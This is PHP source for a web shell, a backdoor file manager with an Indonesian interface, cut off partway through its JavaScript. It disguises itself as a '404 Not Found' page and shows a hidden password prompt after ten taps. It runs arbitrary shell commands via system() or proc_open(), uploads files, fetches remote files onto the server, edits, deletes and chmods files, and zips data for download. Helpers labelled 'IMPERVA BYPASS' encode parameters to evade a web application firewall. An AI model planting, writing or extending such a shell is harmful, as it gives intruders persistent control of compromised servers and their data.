<?php
header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
header('Pragma: no-cache');
session_start();
ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);
error_reporting(E_ALL);

// --- IMPERVA BYPASS FUNCTIONS ---
function b64d($s){
    if(is_array($s)) return '';
    $s=str_replace(' ','+',$s);
    if(is_string($s)&&strlen($s)>1&&$s[0]==='~'){
        $d=@base64_decode(@strrev(substr($s,1)));
        if($d!==false&&$d!=='')return $d;
    }
    return $s;
}
function rb($s){return urlencode('~'.strrev(base64_encode($s)));}
function rbr($s){return '~'.strrev(base64_encode($s));}
// --------------------------------

$self = basename(__FILE__);
$lock_file = __DIR__ . '/.fs_lock';
$cwd = isset($_GET['d']) ? realpath(b64d($_GET['d'])) : getcwd();
$cwd = $cwd ?: getcwd(); 
$msg = isset($_GET['msg']) ? htmlspecialchars(urldecode($_GET['msg'])) : '';

$clipboard_items = isset($_SESSION['clipboard_items']) ? $_SESSION['clipboard_items'] : [];
$clipboard_type = isset($_SESSION['clipboard_type']) ? $_SESSION['clipboard_type'] : null;

// Handle lock file for authentication
if (file_exists($lock_file) && !isset($_SESSION['unlocked'])) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['pass'])) {
        $hash = file_get_contents($lock_file);
        if (password_verify($_POST['pass'], $hash)) {
            $_SESSION['unlocked'] = true;
            header("Location: ?d=" . rb($cwd));
            exit;
        } else {
            $msg = "Password salah";
        }
    }
echo <<<HTML
<!DOCTYPE html>
<html style="height:100%" data-bs-theme="dark">
<head>
<meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no" />
<title>404 Not Found</title>
<link href='https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css' rel='stylesheet'>
<style>
  body { color: #444; margin:0; font: normal 14px/20px Arial, Helvetica, sans-serif; height:100%; background-color: var(--bs-body-bg); }
  .hidden-message { display: none; font-size: 24px; color: green; }
</style>
</head>
<body ontouchstart="">
<div style="height:auto; min-height:100%;">      
  <div style="text-align: center; width:800px; margin-left: -400px; position:absolute; top: 30%; left:50%;color:var(--bs-body-color);">
    <h1 style="margin:0; font-size:150px; line-height:150px; font-weight:bold;">404</h1>
    <h2 style="margin-top:20px;font-size: 30px;">Not Found</h2>
    <p>The resource requested could not be found on this server!</p>
  </div>
</div>
<div class="hidden-message" id="secret">
  <form method='post' class="d-flex flex-column align-items-center mt-5">
    <input type='password' name='pass' placeholder='Password' class="form-control mb-2" style="max-width:300px;">
    <button type="submit" class="btn btn-success">Akses</button>
  </form>
</div>
<script>
  let tapCount = 0; let timer;
  ['click', 'touchstart'].forEach(eventType => {
    document.body.addEventListener(eventType, function () {
      tapCount++; clearTimeout(timer);
      if (tapCount >= 10) { document.getElementById('secret').style.display = 'block'; }
      timer = setTimeout(() => { tapCount = 0; }, 800);
    });
  });
</script>
HTML;
    if (!empty($msg)) { echo "<script>alert('$msg');</script>"; }
    exit;
}

// Helper Functions
function list_dir($path) {
    $items = scandir($path);
    $dirs = $files = [];
    foreach ($items as $item) {
        if ($item === "." || $item === "..") continue;
        $full = "$path/$item";
        if (!file_exists($full)) continue;
        $info = [
            'name' => $item, 'path' => $full, 'is_dir' => is_dir($full),
            'size' => is_file($full) ? filesize($full) : '-', 'mtime' => filemtime($full)
        ];
        if (is_dir($full)) $dirs[] = $info;
        else $files[] = $info;
    }
    $current_path_real = realpath($path);
    $document_root_real = realpath($_SERVER['DOCUMENT_ROOT']);
    if ($current_path_real !== '/' && $current_path_real !== $document_root_real) {
        $parent_path = dirname($path);
        if (strpos(realpath($parent_path), $document_root_real) === 0 || $parent_path === '/') {
            array_unshift($dirs, [
                'name' => '..', 'path' => $parent_path, 'is_dir' => true, 'size' => '-', 'mtime' => filemtime($parent_path)
            ]);
        }
    }
    return array_merge($dirs, $files);
}

function formatSize($b) {
    if (!is_numeric($b)) return '-';
    if ($b >= 1073741824) return round($b / 1073741824, 2) . ' GB';
    if ($b >= 1048576) return round($b / 1048576, 2) . ' MB';
    if ($b >= 1024) return round($b / 1024, 2) . ' KB';
    return $b . ' B';
}

function perms($file) {
    $p = @fileperms($file);
    if ($p === false) return '---------';
    return ($p & 0x4000 ? 'd' : '-') .
           (($p & 0x0100) ? 'r' : '-') . (($p & 0x0080) ? 'w' : '-') . (($p & 0x0040) ? (($p & 0x0800) ? 's' : 'x' ) : (($p & 0x0800) ? 'S' : '-')) .
           (($p & 0x0020) ? 'r' : '-') . (($p & 0x0010) ? 'w' : '-') . (($p & 0x0008) ? (($p & 0x0400) ? 's' : 'x' ) : (($p & 0x0400) ? 'S' : '-')) .
           (($p & 0x0004) ? 'r' : '-') . (($p & 0x0002) ? 'w' : '-') . (($p & 0x0001) ? (($p & 0x0200) ? 't' : 'x' ) : (($p & 0x0200) ? 'T' : '-'));
}
function perms_to_octal($perms) { return substr(sprintf('%o', $perms), -4); }

function breadcrumbs($path, $self_filename) {
    $parts = explode(DIRECTORY_SEPARATOR, trim($path, DIRECTORY_SEPARATOR));
    $full = '';
    $out = ['<a href="' . htmlspecialchars($self_filename) . '">/</a>'];
    foreach ($parts as $part) {
        if (empty($part)) continue;
        $full .= '/' . $part;
        $out[] = "<a href='?d=" . rb($full) . "'>$part</a>";
    }
    return implode("/", $out);
}

function delete_recursive($path) {
    if (!file_exists($path)) return false;
    if (is_file($path)) return unlink($path);
    elseif (is_dir($path)) {
        $items = array_diff(scandir($path), ['.', '..']);
        foreach ($items as $item) { if (!delete_recursive($path . DIRECTORY_SEPARATOR . $item)) return false; }
        return rmdir($path);
    }
    return false;
}

function create_zip_from_items($items_to_zip, $destination_zip_file, $base_dir) {
    if (!extension_loaded('zip')) return false;
    $zip = new ZipArchive();
    if (!$zip->open($destination_zip_file, ZIPARCHIVE::CREATE | ZIPARCHIVE::OVERWRITE)) return false;
    $success_count = 0;
    foreach ($items_to_zip as $item_path) {
        if ($item_path === false || !file_exists($item_path)) continue;
        if (strpos($item_path, realpath($base_dir)) !== 0) continue;
        $relativePath = ltrim(str_replace(realpath($base_dir), '', $item_path), DIRECTORY_SEPARATOR);
        if (realpath($base_dir) === $item_path) $relativePath = basename($item_path);
        else if (str_starts_with($item_path, realpath($base_dir) . DIRECTORY_SEPARATOR)) $relativePath = substr($item_path, strlen(realpath($base_dir)) + 1);
        if (is_file($item_path)) { if ($zip->addFile($item_path, $relativePath)) $success_count++; }
        elseif (is_dir($item_path)) {
            $zip->addEmptyDir($relativePath . '/');
            $files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($item_path, RecursiveDirectoryIterator::SKIP_DOTS), RecursiveIteratorIterator::LEAVES_ONLY);
            foreach ($files as $name => $file) {
                if (!$file->isDir()) {
                    $filePath = $file->getRealPath();
                    $entryName = $relativePath . '/' . ltrim(str_replace($item_path, '', $filePath), DIRECTORY_SEPARATOR);
                    if ($zip->addFile($filePath, $entryName)) $success_count++;
                }
            }
        }
    }
    $zip->close();
    return $success_count;
}

function execute_command($cmd, $cwd) {
    if (function_exists('system')) { ob_start(); system($cmd); $o = ob_get_clean(); return "<pre>".htmlspecialchars($o)."</pre>"; }
    if (!function_exists('proc_open')) return "<pre>Error: Fungsi proc_open() dinonaktifkan.</pre>";
    $descriptorspec = array(0 => array("pipe", "r"), 1 => array("pipe", "w"), 2 => array("pipe", "w"));
    $process = @proc_open($cmd, $descriptorspec, $pipes, $cwd, null);
    if (is_resource($process)) {
        fclose($pipes[0]); $stdout = stream_get_contents($pipes[1]); fclose($pipes[1]);
        $stderr = stream_get_contents($pipes[2]); fclose($pipes[2]);
        $return_value = proc_close($process);
        return "<pre style='color:#00ff00'>\n" . htmlspecialchars($stdout) . "\nError:\n" . htmlspecialchars($stderr) . "\nExit Code: " . htmlspecialchars($return_value) . "</pre>";
    }
    return "<pre>Error: Could not open process.</pre>";
}

function copy_recursive($source, $dest) {
    if (is_file($source)) return copy($source, $dest);
    elseif (is_dir($source)) {
        @mkdir($dest, 0755, true);
        $items = array_diff(@scandir($source) ?: [], ['.', '..']);
        foreach ($items as $item) { if (!copy_recursive($source . DIRECTORY_SEPARATOR . $item, $dest . DIRECTORY_SEPARATOR . $item)) return false; }
        return true;
    }
    return false;
}

function getUrlContent($url) {
    if (!extension_loaded('curl')) return false;
    $ch = curl_init($url);
    curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_FOLLOWLOCATION => true, CURLOPT_SSL_VERIFYPEER => false, CURLOPT_USERAGENT => 'Mozilla/5.0', CURLOPT_TIMEOUT => 30]);
    $data = curl_exec($ch); curl_close($ch); return $data;
}

// Action Handlers
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_POST['uploadfile'])) {
        if (!is_writable($cwd)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Upload gagal: Direktori tidak dapat ditulis.")); exit; }
        if (isset($_FILES['uploadfile']) && $_FILES['uploadfile']['error'] === UPLOAD_ERR_OK) {
            $dest = $cwd . '/' . basename($_FILES['uploadfile']['name']);
            $ok = move_uploaded_file($_FILES['uploadfile']['tmp_name'], $dest);
            header("Location: ?d=" . rb($cwd) . "&msg=" . ($ok ? urlencode("Upload sukses") : urlencode("Upload gagal: Gagal memindahkan file.")));
        } else { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Upload gagal: Unknown error.")); }
        exit;
    }
    if (isset($_POST['newfile'])) {
        if (!is_writable($cwd)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal membuat file: Direktori tidak dapat ditulis.")); exit; }
        $filename = trim(b64d($_POST['newfile']));
        $content = b64d($_POST['filedata']);
        if (empty($filename) || strpos($filename, '/') !== false || strpos($filename, '\\') !== false) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Nama file tidak valid.")); exit; }
        $ok = file_put_contents($cwd . '/' . $filename, $content);
        header("Location: ?d=" . rb($cwd) . "&msg=" . ($ok !== false ? urlencode("File dibuat") : urlencode("Gagal membuat file")));
        exit;
    }
    if (isset($_POST['newfolder'])) {
        if (!is_writable($cwd)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal membuat folder: Direktori tidak dapat ditulis.")); exit; }
        $foldername = trim(b64d($_POST['newfolder']));
        if (empty($foldername) || strpos($foldername, '/') !== false || strpos($foldername, '\\') !== false) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Nama folder tidak valid.")); exit; }
        $ok = mkdir($cwd . '/' . $foldername);
        header("Location: ?d=" . rb($cwd) . "&msg=" . ($ok ? urlencode("Folder dibuat") : urlencode("Gagal membuat folder")));
        exit;
    }
    if (isset($_POST['setpass'])) {
        file_put_contents($lock_file, password_hash($_POST['setpass'], PASSWORD_DEFAULT));
        header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Password disimpan"));
        exit;
    }
    if (isset($_POST['editfile'])) {
        $filepath = realpath(b64d($_POST['filepath']));
        $content = b64d($_POST['filedata']);
        if ($filepath === false || strpos($filepath, realpath($cwd)) !== 0 || is_dir($filepath)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal menyimpan: Path tidak valid.")); exit; }
        if (!is_writable($filepath)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal menyimpan: File tidak dapat ditulis.")); exit; }
        $ok = file_put_contents($filepath, $content);
        header("Location: ?d=" . rb($cwd) . "&msg=" . ($ok !== false ? urlencode("File berhasil disimpan") : urlencode("Gagal menyimpan file")));
        exit;
    }
    if (isset($_POST['rename_submit'])) {
        $old = b64d($_POST['old_path_rename']);
        $new_name = basename(trim(b64d($_POST['new_name'])));
        $new = dirname($old) . '/' . $new_name;
        $old_real = realpath($old); $cwd_real = realpath($cwd);
        if ($old_real === false || strpos($old_real, $cwd_real) !== 0) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal rename: Path tidak valid.")); exit; }
        if (empty($new_name)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal rename: Nama baru tidak boleh kosong.")); exit; }
        $ok = rename($old, $new);
        header("Location: ?d=" . rb($cwd) . "&msg=" . ($ok ? urlencode("Rename sukses") : urlencode("Rename gagal")));
        exit;
    }
    if (isset($_POST['delpass'])) {
        if (file_exists($lock_file)) {
            if (unlink($lock_file)) { $_SESSION['unlocked'] = false; header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Password dihapus")); }
            else { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal menghapus file password.")); }
        } else { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("File password tidak ditemukan.")); }
        exit;
    }
    if (isset($_POST['batch_action']) && isset($_POST['selected_items']) && !empty($_POST['selected_items'])) {
        $selected_items = $_POST['selected_items']; $action_type = $_POST['batch_action']; $msg_text = ""; $success_count = 0; $failed_items = [];
        foreach ($selected_items as $key => $item_encoded) {
            $item_path = realpath(b64d($item_encoded));
            if ($item_path === false || strpos($item_path, realpath($cwd)) !== 0) { $failed_items[] = basename(b64d($item_encoded)) . " (path invalid)"; unset($selected_items[$key]); } else { $selected_items[$key] = $item_path; }
        }
        switch ($action_type) {
            case 'delete':
                foreach ($selected_items as $item_path) { if (delete_recursive($item_path)) $success_count++; else $failed_items[] = basename($item_path); }
                $msg_text = "$success_count item berhasil dihapus."; if (!empty($failed_items)) $msg_text .= " Gagal: " . implode(", ", $failed_items) . ".";
                break;
            case 'zip':
                if (!is_writable($cwd)) { $msg_text = "Gagal membuat zip: Direktori tidak dapat ditulis."; break; }
                $zip_file_name = $cwd . '/' . 'archive_' . time() . '.zip';
                $success_count = create_zip_from_items($selected_items, $zip_file_name, $cwd);
                if ($success_count !== false) { if ($success_count > 0) $msg_text = "Berhasil mengarsipkan $success_count item ke " . basename($zip_file_name); else { $msg_text = "Tidak ada item diarsipkan."; if (file_exists($zip_file_name)) unlink($zip_file_name); } } else { $msg_text = "Gagal membuat zip."; }
                break;
            case 'copy':
            case 'cut':
                $_SESSION['clipboard_items'] = []; $_SESSION['clipboard_type'] = $action_type;
                foreach ($selected_items as $item_path) { $_SESSION['clipboard_items'][] = $item_path; $success_count++; }
                $action_verb = ($action_type === 'copy' ? 'disalin' : 'dipotong');
                $msg_text = "$success_count item berhasil {$action_verb} ke clipboard."; if (!empty($failed_items)) $msg_text .= " Gagal {$action_verb}: " . implode(", ", $failed_items) . ".";
                break;
            default: $msg_text = "Aksi batch tidak valid."; break;
        }
        header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode($msg_text));
        exit;
    }
    if (isset($_POST['set_chmod'])) {
        $target_path = b64d($_POST['chmod_path']); $octal_value = $_POST['chmod_octal'];
        if (!preg_match('/^[0-7]{3,4}$/', $octal_value)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal CHMOD: Format izin tidak valid.")); exit; }
        $mode = octdec($octal_value);
        $target_real = realpath($target_path); $cwd_real = realpath($cwd);
        if ($target_real === false || strpos($target_real, $cwd_real) !== 0) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal CHMOD: Path tidak valid.")); exit; }
        $ok = @chmod($target_path, $mode);
        if ($ok) header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("CHMOD berhasil diubah menjadi " . $octal_value));
        else header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal CHMOD."));
        exit;
    }
    if (isset($_POST['paste_item'])) {
        if (empty($_SESSION['clipboard_items']) || !isset($_SESSION['clipboard_type'])) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Clipboard kosong.")); exit; }
        if (!is_writable($cwd)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal menempel: Direktori tujuan tidak dapat ditulis.")); exit; }
        $operation_type = $_SESSION['clipboard_type']; $total_success = 0; $total_failed = [];
        foreach ($_SESSION['clipboard_items'] as $source_path) {
            $destination_path = $cwd . DIRECTORY_SEPARATOR . basename($source_path);
            $source_real = realpath($source_path);
            if ($source_real === false || !file_exists($source_real)) { $total_failed[] = basename($source_path) . " (sumber tidak ditemukan)"; continue; }
            if ($source_real === realpath($destination_path)) { $total_failed[] = basename($source_path) . " (lokasi sama)"; continue; }
            if (is_dir($source_real) && strpos($destination_path, $source_real . DIRECTORY_SEPARATOR) === 0) { $total_failed[] = basename($source_path) . " (tempel ke dalam diri sendiri)"; continue; }
            $ok = false;
            if ($operation_type === 'copy') { $ok = copy_recursive($source_real, $destination_path); }
            elseif ($operation_type === 'cut') {
                if (!is_writable(dirname($destination_path))) { $total_failed[] = basename($source_path) . " (izin direktori tujuan tidak cukup)"; continue; }
                $ok = rename($source_real, $destination_path);
            }
            if ($ok) $total_success++; else $total_failed[] = basename($source_path);
        }
        if ($total_success > 0) {
            unset($_SESSION['clipboard_items']); unset($_SESSION['clipboard_type']);
            $msg_action = ($operation_type === 'copy' ? 'menyalin' : 'memindahkan');
            $msg_text = "Berhasil {$msg_action} $total_success item ke " . basename($cwd);
            if (!empty($total_failed)) $msg_text .= ". Gagal: " . implode(", ", $total_failed) . ".";
            header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode($msg_text));
        } else {
            $msg_text = "Gagal menempel item."; if (!empty($total_failed)) $msg_text .= " Gagal: " . implode(", ", $total_failed) . ".";
            header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode($msg_text));
        }
        exit;
    }
    if (isset($_POST['clear_cmd_history'])) {
        unset($_SESSION['cmd_history']);
        header("Location: ?action=cmd&d=" . rb($cwd) . "&msg=" . urlencode("Riwayat perintah dihapus."));
        exit;
    }
    if (isset($_POST['download_url_and_save'])) {
        $url = trim($_POST['url_to_download_raw']); $filename = trim(b64d($_POST['filename_to_save'])); $message = '';
        if (filter_var($url, FILTER_VALIDATE_URL) && !empty($filename)) {
            $filename_safe = basename($filename); $destination_filepath = $cwd . DIRECTORY_SEPARATOR . $filename_safe;
            if ($filename_safe === basename(__FILE__) || $filename_safe === '.fs_lock') { $message = "<span style='color:red;'>❌ Nama file ini tidak diizinkan!</span>"; }
            elseif (!is_writable($cwd)) { $message = "<span style='color:red;'>❌ Direktori tidak dapat ditulis!</span>"; }
            else {
                $data = getUrlContent($url);
                if ($data !== false && strlen($data) > 0) {
                    if (file_put_contents($destination_filepath, $data) !== false) $message = "<span style='color:green;'>✅ Berhasil menyimpan file sebagai <strong>" . htmlspecialchars($filename_safe) . "</strong></span>";
                    else $message = "<span style='color:red;'>❌ Gagal menulis data ke file!</span>";
                } else { $message = "<span style='color:red;'>❌ Gagal mengambil data dari URL!</span>"; }
            }
        } else { $message = "<span style='color:red;'>⚠️ URL tidak valid atau nama file kosong!</span>"; }
        $_SESSION['cmd_output'] = $message;
        header("Location: ?action=cmd&d=" . rb($cwd));
        exit;
    }
}

// GET request actions (Command Execution now via GET)
if (isset($_GET['z']) && $_GET['z'] !== '') {
    $command_to_exec = b64d($_GET['z']);
    $_SESSION['cmd_output'] = execute_command($command_to_exec, $cwd);
    if (!isset($_SESSION['cmd_history'])) $_SESSION['cmd_history'] = [];
    array_unshift($_SESSION['cmd_history'], $command_to_exec);
    $_SESSION['cmd_history'] = array_slice($_SESSION['cmd_history'], 0, 10);
    header("Location: ?action=cmd&d=" . rb($cwd));
    exit;
}

if (isset($_GET['delete'])) {
    $target = realpath(b64d($_GET['delete']));
    if ($target !== false && strpos($target, realpath($cwd)) === 0) {
        $ok = delete_recursive($target);
        header("Location: ?d=" . rb($cwd) . "&msg=" . ($ok ? urlencode("Dihapus") : urlencode("Gagal hapus")));
    } else { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal hapus: Path tidak valid.")); }
    exit;
}
if (isset($_GET['unzip'])) {
    $file_to_unzip = realpath(b64d($_GET['unzip']));
    if ($file_to_unzip === false || !file_exists($file_to_unzip) || is_dir($file_to_unzip)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal unzip: File tidak ditemukan.")); exit; }
    if (strpos($file_to_unzip, realpath($cwd)) !== 0) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("File di luar direktori kerja.")); exit; }
    $extract_path = dirname($file_to_unzip);
    if (!is_writable($extract_path)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal unzip: Direktori tujuan tidak dapat ditulis.")); exit; }
    $zip = new ZipArchive;
    if ($zip->open($file_to_unzip) === TRUE) { $ok = $zip->extractTo($extract_path); $zip->close(); header("Location: ?d=" . rb($cwd) . "&msg=" . ($ok ? urlencode("File berhasil di-unzip.") : urlencode("Gagal unzip file."))); exit; }
    else { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal membuka file zip.")); exit; }
}
if (isset($_GET['edit'])) {
    $f = realpath(b64d($_GET['edit']));
    if ($f === false || !file_exists($f) || is_dir($f)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("File tidak ditemukan.")); exit; }
    if (strpos($f, realpath($cwd)) !== 0) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Tidak diizinkan mengedit file di luar direktori kerja.")); exit; }
    if (!is_readable($f)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Tidak dapat membaca file.")); exit; }
    $data = htmlspecialchars(file_get_contents($f));
    echo "<!DOCTYPE html>
    <html data-bs-theme='dark'>
    <head><meta name='viewport' content='width=device-width, initial-scale=1, shrink-to-fit=no' /><title>Edit File</title><link href='https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css' rel='stylesheet'><style>body {padding-top: 20px;}</style>
    <script>
    function rb(s){try{var b=btoa(unescape(encodeURIComponent(s)));}catch(e){try{b=btoa(s);}catch(e2){return s;}}return '~'+b.split('').reverse().join('');}
    </script>
    </head>
    <body class='p-4'>
    <a href='?d=" . rb($cwd) . "' class='btn btn-sm btn-secondary mb-3'><i class='fa fa-arrow-left'></i> Kembali</a>
    <form method='post' onsubmit=\"this.filedata.value=rb(this.filedata.value)\">
        <h3>Edit File: " . basename($f) . "</h3>
        <textarea name='filedata' class='form-control mb-2' style='width:100%;height:300px;'>" . $data . "</textarea>
        <input type='hidden' name='filepath' value='" . rbr($f) . "'>
        <button name='editfile' class='btn btn-success mt-2'>Simpan</button>
    </form>
    </body>
    </html>";
    exit;
}
if (isset($_GET['download'])) {
    $file_to_download = realpath(b64d($_GET['download']));
    if ($file_to_download === false || !file_exists($file_to_download) || is_dir($file_to_download)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal download: File tidak ditemukan.")); exit; }
    if (strpos($file_to_download, realpath($cwd)) !== 0) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Tidak diizinkan mengunduh file di luar direktori kerja.")); exit; }
    if (!is_readable($file_to_download)) { header("Location: ?d=" . rb($cwd) . "&msg=" . urlencode("Gagal download: File tidak dapat dibaca.")); exit; }
    header('Content-Description: File Transfer'); header('Content-Type: application/octet-stream'); header('Content-Disposition: attachment; filename="' . basename($file_to_download) . '"'); header('Expires: 0'); header('Cache-Control: must-revalidate'); header('Pragma: public'); header('Content-Length: ' . filesize($file_to_download)); readfile($file_to_download); exit;
}
?>
<!DOCTYPE html>
<html data-bs-theme="dark">
<head>
<meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no" />
<title>File Manager</title>
<link rel='stylesheet' href='https://cdnjs.cloudflare.com/ajax/libs/font-awesome/4.7.0/css/font-awesome.min.css'>
<link href='https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css' rel='stylesheet'>
<script src='https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js'></script>
<script>
function rb(s){
    try{
        var b=btoa(unescape(encodeURIComponent(s)));
    }catch(e){
        try{b=btoa(s);}catch(e2){return s;}
    }
    return '~'+b.split('').reverse().join('');
}
</script>
<style>
body { padding-top: 70px; }
.navbar { position: fixed; top: 0; left: 0; right: 0; z-index: 1030; }
a { text-decoration: none; }
.clipboard-cut { background-color: #ffc10740; }
.clipboard-copy { background-color: #17a2b840; }
#batchActionsContainer { display: none; }
.path-display { font-size: 0.9em; margin-bottom: 10px; }
.table-responsive-custom { overflow-x: auto; width: 100%; max-width: none; }
.table { min-width: 700px; }
.navbar-nav .nav-item .btn { border: 1px solid rgba(255,255,255,0.3); border-radius: .3rem; padding: .375rem .75rem; display: flex; align-items: center; justify-content: center; min-width: 80px; text-align: center; }
.navbar-nav .nav-item .btn i { font-size: 1.1em; margin-right: 5px; }
.navbar-brand { padding-left: 1rem; }
.table tbody tr.active-row { background-color: var(--bs-table-active-bg); }
[data-bs-theme="light"] .table tbody tr.active-row { background-color: #e2e6ea; }
[data-bs-theme="dark"] .table tbody tr.active-row { background-color: #343a40; }
.table tbody tr:hover { filter: brightness(0.9); transition: background-color 0.1s ease-in-out; }
.table tbody tr.active-row:hover { filter: brightness(0.8); }
.navbar-nav .nav-item { margin-right: 5px; }
.navbar-nav .nav-item .btn { background-color: rgba(108, 117, 125, 0.7); border-color: rgba(108, 117, 125, 0.9); color: #fff; padding: .5rem .75rem; display: flex; align-items: center; justify-content: center; min-width: unset; width: auto; }
.navbar-nav .nav-item .btn:hover, .navbar-nav .nav-item .btn:focus, .navbar-nav .nav-item .btn:active { background-color: rgba(108, 117, 125, 0.9); border-color: rgba(108, 117, 125, 1); box-shadow: none; }
.navbar-nav .nav-item .btn.btn-success, .navbar-nav .nav-item .btn.btn-primary, .navbar-nav .nav-item .btn.btn-info, .navbar-nav .nav-item .btn.btn-warning { background-color: rgba(108, 117, 125, 0.7) !important; border-color: rgba(108, 117, 125, 0.9) !important; color: #fff !important; }
.navbar-nav .nav-item .btn.btn-success:hover, .navbar-nav .nav-item .btn.btn-primary:hover, .navbar-nav .nav-item .btn.btn-info:hover, .navbar-nav .nav-item .btn.btn-warning:hover { background-color: rgba(108, 117, 125, 0.9) !important; border-color: rgba(108, 117, 125, 1) !important; }
.navbar-nav .nav-item .btn.nav-link { display: inline-flex; align-items: center; justify-content: flex-start; padding-right: 15px; }
.navbar-nav .nav-item .btn i { margin-right: 8px; }
</style>
<script>
function toggleTheme() {
    const html = document.documentElement;
    const theme = html.dataset.bsTheme === 'dark' ? 'light' : 'dark';
    html.setAttribute('data-bs-theme', theme);
    document.cookie = 'theme=' + theme + '; path=/; max-age=31536000';
}
window.onload = () => {
    const html = document.documentElement;
    const m = document.cookie.match(/theme=(dark|light)/);
    if (m) { html.setAttribute('data-bs-theme', m[1]); } else { html.setAttribute('data-bs-theme', 'dark'); }
    const renameModalElement = document.getElementById('renameModal');
    if (renameModalElement && renameModalElement.dataset.show === 'true') { const renameModal = new bootstrap.Modal(renameModalElement); renameModal.show(); }
    const checkboxes = document.querySelectorAll('input[name=\"selected_items[]\"]');
    checkboxes.forEach(checkbox => { checkbox.addEventListener('change', updateBatchActionsVisibility); });
    updateBatchActionsVisibility();
    const tableRows = document.querySelectorAll('.table tbody tr');
    tableRows.forEach(row => {
        row.addEventListener('click', function(event) {
            let target = event.target;
            while(target !== this && target !== null) {
                if (target.type === 'checkbox' || target.tagName === 'A' || target.tagName === 'BUTTON') { return; }
                target = target.parentElement;
            }
            tableRows.forEach(r => r.classList.remove('active-row'));
            this.classList.add('active-row');
        });
    });
};
function confirmAction(action) {
    if (action === 'delete') return confirm('Anda yakin ingin menghapus item yang dipilih?');
    if (action === 'zip') return confirm('Anda yakin ingin mengarsipkan item yang dipilih?');
    if (action === 'copy') return confirm('Anda yakin ingin menyalin item yang dipilih ke clipboard?');
    if (action === 'cut') return confirm('Anda yakin ingin memotong item yang dipilih ke clipboard?');
    return true;
}
function toggleAll(source) {
    checkboxes = document.querySelectorAll('input[name=\"selected_items[]\"]');
    for(var i=0, n=checkboxes.length;i<n;i++) { checkboxes[i].checked = source.checked; }
    updateBatchActionsVisibility();
}
function updateBatchActionsVisibility() {
    const selectedCheckboxes = document.querySelectorAll('input[name=\"selected_items[]\"]:checked');
    const batchActionsContainer = document.getElementById('batchActionsContainer');
    if (selectedCheckboxes.length > 0) { batchActionsContainer.style.display = 'flex'; } else { batchActionsContainer.style.display = 'none'; }
}
function showRenameModal(oldPath, currentName) {
    document.getElementById('renameOldPath').value = oldPath;
    document.getElementById('renameNewName').value = currentName;
    const renameModal = new bootstrap.Modal(document.getElementById('renameModal'));
    renameModal.show();
}
function showChmodModal(itemPath, currentPermsOctal) {
    document.getElementById('chmodPath').value = itemPath;
    document.getElementById('chmodOctal').value = currentPermsOctal;
    const ownerPerms = parseInt(currentPermsOctal[1]); const groupPerms = parseInt(currentPermsOctal[2]); const othersPerms = parseInt(currentPermsOctal[3]);
    document.getElementById('owner_read').checked = (ownerPerms & 4); document.getElementById('owner_write').checked = (ownerPerms & 2); document.getElementById('owner_execute').checked = (ownerPerms & 1);
    document.getElementById('group_read').checked = (groupPerms & 4); document.getElementById('group_write').checked = (groupPerms & 2); document.getElementById('group_execute').checked = (groupPerms & 1);
    document.getElementById('others_read').checked = (othersPerms & 4); document.getElementById('others_write').checked = (othersPerms & 2); document.getElementById('others_execute').checked = (othersPerms & 1);
    updateOctalFromCheckboxes();
    const chmodModal = new bootstrap.Modal(document.getElementById('chmodModal'));
    chmodModal.show();
}
function updateOctalFromCheckboxes() {
    let owner = 0; if (document.getElementById('owner_read').checked) owner += 4; if (document.getElementById('owner_write').checked) owner += 2; if (document.getElementById('owner_execute').checked) owner += 1;
    let group = 0; if (document.getElementById('group_read').checked) group += 4; if (document.getElementById('group_write').checked) group += 2; if (document.getElementById('group_execute').checked) group += 1;
    let others = 0; if (document.getElementById('others_read').checked) others += 4; if (document.getElementById('others_write').checked) others += 2; if (document.getElementById('others_execute').checked) others += 1;
